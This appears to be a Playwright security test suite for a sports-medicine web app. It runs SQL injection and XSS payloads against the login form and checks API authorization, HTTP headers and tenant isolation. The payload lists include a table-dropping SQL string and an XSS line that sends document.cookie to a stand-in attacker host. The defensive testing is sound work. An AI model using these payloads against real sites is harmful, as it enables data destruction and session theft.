import { test, expect, request } from '@playwright/test'

/**
 * security.spec.ts
 * ─────────────────
 * Pruebas de seguridad crítica para MedSoccer Pro:
 * - Inyección SQL (SQLi) en formularios
 * - Cross-Site Scripting (XSS) en campos de lesiones
 * - Aislamiento multi-tenant (un usuario NO puede ver datos de otro equipo)
 * - Protección de API endpoints
 * - Validación de JWT
 *
 * ⚠️  Estos tests NO usan storageState: corren como usuario anónimo
 *     o con tokens manipulados para probar los límites de seguridad.
 */

// ─── PAYLOADS DE ATAQUE ─────────────────────────────────────────────────────
const SQL_INJECTION_PAYLOADS = [
  "' OR '1'='1",
  "'; DROP TABLE players; --",
  "1' UNION SELECT * FROM auth.users--",
  "admin'--",
  "' OR 1=1--",
  "' AND SLEEP(5)--",
]

const XSS_PAYLOADS = [
  '<script>alert("XSS")</script>',
  '<img src=x onerror=alert(1)>',
  'javascript:alert(1)',
  '<svg onload=alert(1)>',
  '"><script>document.cookie</script>',
  "'; fetch('https://attacker.com?c='+document.cookie) //",
]

// ─── Tests sin Autenticación ─────────────────────────────────────────────────
test.describe('Seguridad - Acceso no autenticado a API', () => {

  test('API de jugadores rechaza peticiones sin token', async ({ request }) => {
    const response = await request.get('/api/players')
    // Debe devolver 401 Unauthorized, no datos
    expect([401, 403, 405]).toContain(response.status())
  })

  test('API de lesiones rechaza peticiones sin token', async ({ request }) => {
    const response = await request.get('/api/injuries')
    expect([401, 403, 405]).toContain(response.status())
  })

  test('API de evaluaciones médicas rechaza peticiones sin token', async ({ request }) => {
    const response = await request.get('/api/medical-assessments')
    expect([401, 403, 405]).toContain(response.status())
  })

  test('no se pueden acceder a datos de organización via URL directa sin auth', async ({ page }) => {
    // Intentar acceder a una ruta con ID de organización específico
    await page.goto('/players')
    await expect(page).toHaveURL(/login/, { timeout: 10_000 })
  })
})

// ─── Inyección SQL en Formularios ────────────────────────────────────────────
test.describe('SQL Injection - Formulario de Login', () => {
  for (const payload of SQL_INJECTION_PAYLOADS) {
    test(`SQLi en campo email: ${payload.substring(0, 30)}...`, async ({ page }) => {
      await page.goto('/login')

      await page.getByLabel(/email/i).fill(payload)
      await page.getByLabel(/contraseña|password/i).fill('anypassword123')
      await page.getByRole('button', { name: /entrar|sign in|login/i }).click()

      // La app NO debe crashear ni redirigir al dashboard
      await page.waitForTimeout(3_000)
      expect(page.url()).toContain('/login')

      // No debe aparecer contenido de base de datos expuesto
      const pageContent = await page.content()
      expect(pageContent).not.toMatch(/auth\.users|pg_catalog|information_schema|postgres/i)
    })
  }
})

// ─── XSS en Formulario de Login ─────────────────────────────────────────────
test.describe('XSS - Formulario de Login', () => {
  test('campo de email sanitiza payloads XSS', async ({ page }) => {
    await page.goto('/login')

    // Escuchar diálogos (alert, confirm, prompt)
    let alertTriggered = false
    page.on('dialog', async dialog => {
      alertTriggered = true
      await dialog.dismiss()
    })

    for (const payload of XSS_PAYLOADS) {
      await page.getByLabel(/email/i).fill(payload)
      await page.getByLabel(/contraseña|password/i).fill('test123')
      await page.getByRole('button', { name: /entrar|sign in|login/i }).click()
      await page.waitForTimeout(1_000)
    }

    expect(alertTriggered).toBe(false)
  })
})

// ─── Cabeceras de Seguridad HTTP ─────────────────────────────────────────────
test.describe('Cabeceras de Seguridad HTTP', () => {
  const ROUTES_TO_CHECK = ['/login', '/']

  for (const route of ROUTES_TO_CHECK) {
    test(`cabeceras de seguridad en ${route}`, async ({ page }) => {
      const response = await page.goto(route)
      if (!response) return

      const headers = response.headers()

      // X-Content-Type-Options debe ser nosniff
      if (headers['x-content-type-options']) {
        expect(headers['x-content-type-options']).toBe('nosniff')
      }

      // Strict-Transport-Security en producción (Vercel lo añade automáticamente)
      // Solo verificamos en URL HTTPS
      if (page.url().startsWith('https://')) {
        expect(headers['strict-transport-security']).toBeTruthy()
      }

      // La respuesta NO debe incluir X-Powered-By (revela tecnología)
      expect(headers['x-powered-by']).toBeUndefined()

      // Referrer-Policy
      if (headers['referrer-policy']) {
        expect(headers['referrer-policy']).toMatch(
          /no-referrer|strict-origin|same-origin/
        )
      }
    })
  }
})

// ─── Aislamiento Multi-Tenant (Simulación) ───────────────────────────────────
test.describe('Aislamiento Multi-Tenant - Conceptual', () => {
  /**
   * Este test verifica que NO existan endpoints de API que devuelvan
   * datos de organización sin validar el parámetro org_id contra el JWT.
   * La prueba real de RLS se hace con el script SQL de auditoría.
   */
  test('el endpoint no acepta org_id arbitrarios en query string', async ({ page }) => {
    await page.goto('/login')
    // Intentar acceder a datos de otra org con UUID falso
    const fakeOrgId = '00000000-0000-0000-0000-000000000001'
    await page.goto(`/players?org_id=${fakeOrgId}`)
    // Debe redirigir a login (no autenticado)
    await expect(page).toHaveURL(/login/, { timeout: 10_000 })
  })
})
